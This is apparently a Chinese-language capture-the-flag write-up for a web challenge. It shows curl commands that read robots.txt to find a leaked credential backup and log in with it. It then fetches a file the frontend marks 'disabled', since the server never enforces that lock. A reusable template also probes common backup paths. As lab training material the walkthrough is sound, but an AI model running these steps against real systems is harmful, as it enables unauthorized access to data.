---
title: "P8222 元素属性：robots.txt 备份凭据 + 前端 disabled 不是服务端锁"
category: web
source_run: run-0063
date: 2026-12-14
tags: [ctfplus, P8222, robots.txt, 备份文件, 前端校验, 权限绕过, 文件读取]
---

## 题目特征

ctfplus 学习端 P8222「元素属性」，动态容器（HTTP 服务，走代理访问）。题面是一个带登录的
文件管理页面；讨论区 WP 提到「右键删掉 `open[locked]` 的 `disabled` 属性再点」，
但实际不需要浏览器或改 DOM。flag 原文不保留。

判断要点：列表接口返回的 `disabled` 字段只控制前端按钮状态，服务端下载接口不校验锁；
优先重放 API，而不是按 WP 改前端。

## 关键步骤

### 1. `/robots.txt` 指向凭据备份

```bash
curl -s -x http://127.0.0.1:7897 http://<TARGET>/robots.txt
# Disallow: /robotx.txt  （提示 internal credential backup）
curl -s -x http://127.0.0.1:7897 http://<TARGET>/robotx.txt
# 返回 username=... password=...（原文不保留）
```

### 2. 登录并列出文件

```bash
curl -s -x http://127.0.0.1:7897 -c cookies.txt -X POST http://<TARGET>/api/login \
  -H 'content-type: application/json' -d '{"username":"<user>","password":"<pass>"}'
curl -s -x http://127.0.0.1:7897 -b cookies.txt http://<TARGET>/api/files
```

返回两条：`id=flag`（`disabled=false`）和 `id=f14g`（`disabled=true`，`label=secure`）。
`disabled=true` 是前端渲染属性，不是服务端鉴权。

### 3. 直接 GET 敏感条目

```bash
curl -s -x http://127.0.0.1:7897 -b cookies.txt http://<TARGET>/api/files/f14g
# 返回 JSON，content 字段即 flag
```

### 4. 提交

`POST /api/challenge/submit`，body=`{"problemId":"<19位内部id>","answer":"<flag>"}`，
回执 `isCorrect:true, submited:false, score:100`（首解）。

## 可复用命令

```bash
# 侦察模板：robots -> 备份 -> 登录 -> 列表 -> 直接请求 disabled 项
curl -s -x $PROXY http://<TARGET>/robots.txt
for p in robotx.txt robots.txt.bak backup.txt; do
  echo "== $p"; curl -s -x $PROXY -o /dev/null -w '%{http_code} %{size_download}\n' "http://<TARGET>/$p"
done
curl -s -x $PROXY -c cookies.txt -X POST http://<TARGET>/api/login \
  -H 'content-type: application/json' -d '{"username":"<user>","password":"<pass>"}'
curl -s -x $PROXY -b cookies.txt http://<TARGET>/api/files
curl -s -x $PROXY -b cookies.txt http://<TARGET>/api/files/<disabled-id>
```

## 踩坑 / 失败路径

- **按 WP 改 DOM**：`disabled` 删掉只是让按钮能点；直接请求接口更简单，且不依赖浏览器。
- **只抓点击 OPEN 的请求改参数**：可能把目标文件 id 改错；直接用 `/api/files` 列出的 id 构造 GET。
- **忽略 robots.txt**：凭据备份路径通常直接写在 `Disallow:` 里，比目录爆破先看它。
- **以为需要管理员**：示例里普通登录 cookie 就够。
- **把容器地址/凭据写进知识库**：只保留方法与占位符。
